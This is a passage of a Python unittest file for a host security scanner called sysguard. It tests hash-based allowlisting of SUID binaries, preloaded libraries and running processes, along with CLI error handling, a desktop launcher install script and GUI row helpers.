        loaded = self.al.load_allowlist(self.list_path)
        self.assertEqual(loaded[digest]["note"], "my tool")
        self.assertEqual(loaded[digest]["path"], f)
        data = {"allowlist_version": 1,
                "entries": {digest: {"note": "ok"}, "short": {}, "f" * 64: "not-a-dict"}}
        with open(self.list_path, "w") as fh:
            import json as _json
            _json.dump(data, fh)
        self.assertEqual(list(self.al.load_allowlist(self.list_path)), [digest])

    def test_add_file_will_not_record_something_it_cannot_hash(self):
        with self.assertRaises(OSError):
            self.al.add_file(os.path.join(self.dir, "missing"), self.list_path)
        self.assertFalse(os.path.exists(self.list_path))

    # -- applying it -----------------------------------------------------
    def test_matching_binary_is_lowered_to_info_but_keeps_its_identity(self):
        path = self.make_file("suid-tool", b"known good")
        digest = self.al.add_file(path, self.list_path, "vendor tool")
        finding = self.suid_finding(path)
        out, lowered = self.al.apply_allowlist([finding], self.al.load_allowlist(self.list_path))
        self.assertEqual(lowered, 1)
        self.assertEqual(out[0].severity, Severity.INFO)
        self.assertEqual(out[0].fingerprint(), finding.fingerprint())  # baselines still match
        self.assertEqual(out[0].evidence["sha256"], digest)
        self.assertEqual(out[0].evidence["allowlisted"]["original_severity"], "HIGH")
        self.assertIn("vendor tool", out[0].detail)
        self.assertEqual(finding.severity, Severity.HIGH)  # the input is not mutated

    def test_changed_binary_no_longer_matches(self):
        path = self.make_file("suid-tool", b"known good")
        self.al.add_file(path, self.list_path)
        self.make_file("suid-tool", b"replaced by malware")  # same path, new content
        out, lowered = self.al.apply_allowlist(
            [self.suid_finding(path)], self.al.load_allowlist(self.list_path)
        )
        self.assertEqual(lowered, 0)
        self.assertEqual(out[0].severity, Severity.HIGH)
        self.assertNotIn("allowlisted", out[0].evidence)
        self.assertIn("sha256", out[0].evidence)  # still annotated for lookup

    def test_findings_without_a_file_are_untouched(self):
        f = Finding("network", "Listening port 22/tcp", Severity.LOW, "d", {"owner": "sshd"})
        out, lowered = self.al.apply_allowlist([f], {"a" * 64: {}})
        self.assertEqual((out, lowered), ([f], 0))

    def test_info_findings_are_annotated_but_not_counted_as_lowered(self):
        path = self.make_file("known", b"x")
        self.al.add_file(path, self.list_path)
        out, lowered = self.al.apply_allowlist(
            [self.suid_finding(path, Severity.INFO)], self.al.load_allowlist(self.list_path)
        )
        self.assertEqual(lowered, 0)
        self.assertIn("sha256", out[0].evidence)

    def test_preloaded_library_findings_are_matched_by_library_hash(self):
        lib = self.make_file("libfaketime.so", b"\x7fELF fake")
        self.al.add_file(lib, self.list_path)
        f = Finding("ld-preload", "Global injection", Severity.MEDIUM, "d",
                    {"path": "/etc/ld.so.preload", "library": lib})
        out, lowered = self.al.apply_allowlist([f], self.al.load_allowlist(self.list_path))
        self.assertEqual((lowered, out[0].severity), (1, Severity.INFO))

    def test_running_process_is_matched_by_its_running_image_never_its_path(self):
        planted = self.make_file("planted", b"allowlisted content at the path")
        self.al.add_file(planted, self.list_path)
        allow = self.al.load_allowlist(self.list_path)
        proc = Finding("suspicious-process", "Suspicious process: evil", Severity.HIGH, "d",
                       {"pid": 4242, "exe": planted, "exe_deleted": True})
        # The running image is something else entirely.
        with mock.patch.object(self.al, "sha256_running_image", return_value="b" * 64), \
             mock.patch.object(self.al, "sha256_file",
                               side_effect=AssertionError("must not hash the path")):
            out, lowered = self.al.apply_allowlist([proc], allow)
        self.assertEqual((lowered, out[0].severity), (0, Severity.HIGH))
        self.assertEqual(out[0].evidence["sha256"], "b" * 64)
        # And with no readable image there is no hash and no downgrade at all.
        with mock.patch.object(self.al, "sha256_running_image", return_value=None):
            out, lowered = self.al.apply_allowlist([proc], allow)
        self.assertEqual((lowered, out[0].severity), (0, Severity.HIGH))
        self.assertNotIn("sha256", out[0].evidence)

    # -- engine and CLI --------------------------------------------------
    def test_engine_applies_the_allowlist_and_counts_it(self):
        path = self.make_file("t", b"engine")
        self.al.add_file(path, self.list_path)
        detectors_ = {"fake": lambda: [self.suid_finding(path)]}
        with mock.patch.object(engine, "ALL_DETECTORS", detectors_):
            plain = engine.run_scan(["fake"])
            allowed = engine.run_scan(["fake"], allowlist=self.al.load_allowlist(self.list_path))
        self.assertEqual((plain.allowlisted, plain.findings[0].severity), (0, Severity.HIGH))
        self.assertEqual((allowed.allowlisted, allowed.findings[0].severity), (1, Severity.INFO))
        self.assertEqual(allowed.to_dict()["allowlisted"], 1)

    def run_cli(self, *argv):
        import contextlib
        import io
        from sysguard import cli
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(argv))
        return code, out.getvalue(), err.getvalue()

    def test_cli_allow_records_the_hash(self):
        f = self.make_file("tool", b"cli build")
        code, out, _ = self.run_cli("--allow", f, "--note", "mine", "--allowlist", self.list_path)
        self.assertEqual(code, 0)
        digest = self.al.sha256_file(f)
        self.assertIn(digest, out)
        self.assertEqual(self.al.load_allowlist(self.list_path)[digest]["note"], "mine")

    def test_cli_rejects_unhashable_file_and_missing_or_corrupt_allowlists(self):
        code, _, err = self.run_cli("--allow", os.path.join(self.dir, "missing"),
                                    "--allowlist", self.list_path)
        self.assertEqual(code, 1)
        self.assertIn("Could not allowlist", err)
        # An explicitly named allowlist that does not exist is an error, not "empty".
        code, _, err = self.run_cli("--allowlist", self.list_path, "-d", "privilege-path")
        self.assertEqual(code, 1)
        self.assertIn("does not exist", err)
        with open(self.list_path, "w") as fh:
            fh.write("garbage")
        code, _, err = self.run_cli("--allowlist", self.list_path, "-d", "privilege-path")
        self.assertEqual(code, 1)
        self.assertIn("Could not read allowlist", err)

    def test_cli_no_allowlist_ignores_a_corrupt_file(self):
        with open(self.list_path, "w") as fh:
            fh.write("garbage")
        code, _, _ = self.run_cli("--allowlist", self.list_path, "--no-allowlist",
                                  "-d", "privilege-path")
        self.assertIn(code, (0, 2))


class LauncherTests(unittest.TestCase):
    """The packaged .desktop launcher and its install script."""

    ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
    DESKTOP = os.path.join(ROOT, "packaging", "sysguard.desktop")
    SCRIPT = os.path.join(ROOT, "packaging", "install-launcher.sh")

    def setUp(self):
        if not (os.path.isfile(self.DESKTOP) and os.path.isfile(self.SCRIPT)):
            self.skipTest("packaging files are not part of this install")

    def read_entry(self, path):
        entries = {}
        lines = open(path).read().splitlines()
        self.assertEqual(lines[0], "[Desktop Entry]")
        for line in lines[1:]:
            if line.strip() and not line.startswith("#"):
                key, _, value = line.partition("=")
                self.assertNotIn(key, entries, f"duplicate key {key}")
                entries[key] = value
        return entries

    def test_desktop_entry_is_well_formed(self):
        e = self.read_entry(self.DESKTOP)
        self.assertEqual(e["Type"], "Application")
        self.assertTrue(e["Name"] and e["Exec"])
        self.assertEqual(e["Exec"], "sysguard-gui")  # the console script pip installs
        self.assertEqual(e["Terminal"], "false")
        self.assertTrue(e["Categories"].endswith(";"))
        self.assertIn("Security", e["Categories"].split(";"))

    def run_script(self, xdg, *args):
        import subprocess
        return subprocess.run(
            ["sh", self.SCRIPT, *args], capture_output=True, text=True,
            env=dict(os.environ, XDG_DATA_HOME=xdg),
        )

    def test_install_writes_a_working_exec_line_and_uninstall_removes_it(self):
        with tempfile.TemporaryDirectory() as xdg:
            done = self.run_script(xdg)
            self.assertEqual(done.returncode, 0, done.stderr)
            dest = os.path.join(xdg, "applications", "sysguard.desktop")
            exec_line = self.read_entry(dest)["Exec"]
            # Either the installed console script, or this source tree run by python3.
            self.assertTrue(
                exec_line.endswith("sysguard-gui")
                or (f"PYTHONPATH={self.ROOT}" in exec_line and exec_line.endswith("-m sysguard --gui")),
                exec_line,
            )
            self.assertEqual(self.read_entry(dest)["Name"], "sysguard")  # rest of template kept
            gone = self.run_script(xdg, "--uninstall")
            self.assertEqual(gone.returncode, 0)
            self.assertFalse(os.path.exists(dest))

    def test_unknown_argument_is_rejected_without_writing_anything(self):
        with tempfile.TemporaryDirectory() as xdg:
            done = self.run_script(xdg, "--bogus")
            self.assertEqual(done.returncode, 2)
            self.assertFalse(os.path.exists(os.path.join(xdg, "applications")))


_HAS_TK = __import__("importlib.util").util.find_spec("_tkinter") is not None


@unittest.skipUnless(_HAS_TK, "this Python was built without Tk")
class GuiHelperTests(unittest.TestCase):
    """The GUI's row-normalisation helpers (no Tk display required)."""

    def test_row_from_finding_carries_fields_and_status(self):
        from sysguard import gui
        f = Finding("net", "Listening port 22/tcp", Severity.LOW, "detail",
                    {"port": 22}, "close it")
        row = gui._row_from_finding(f, "NEW")
        self.assertEqual(row.status, "NEW")
        self.assertEqual(row.severity, "LOW")
        self.assertEqual(row.category, "net")
        self.assertEqual(row.title, "Listening port 22/tcp")
        self.assertEqual(row.evidence, {"port": 22})

    def test_row_from_finding_defaults_to_no_status(self):
        from sysguard import gui
        f = Finding("c", "t", Severity.INFO, "d")
        self.assertEqual(gui._row_from_finding(f).status, "")

    def test_row_from_dict_tolerates_missing_keys(self):
        from sysguard import gui
        row = gui._row_from_dict({"severity": "HIGH", "title": "gone"}, "RESOLVED")
        self.assertEqual(row.status, "RESOLVED")
        self.assertEqual(row.severity, "HIGH")
        self.assertEqual(row.title, "gone")
        self.assertEqual(row.remediation, "")   # defaulted
        self.assertEqual(row.evidence, {})       # defaulted

    def test_fmt_time_handles_zero(self):
        from sysguard import gui
        self.assertEqual(gui._fmt_time(0), "unknown time")


if __name__ == "__main__":
    unittest.main()
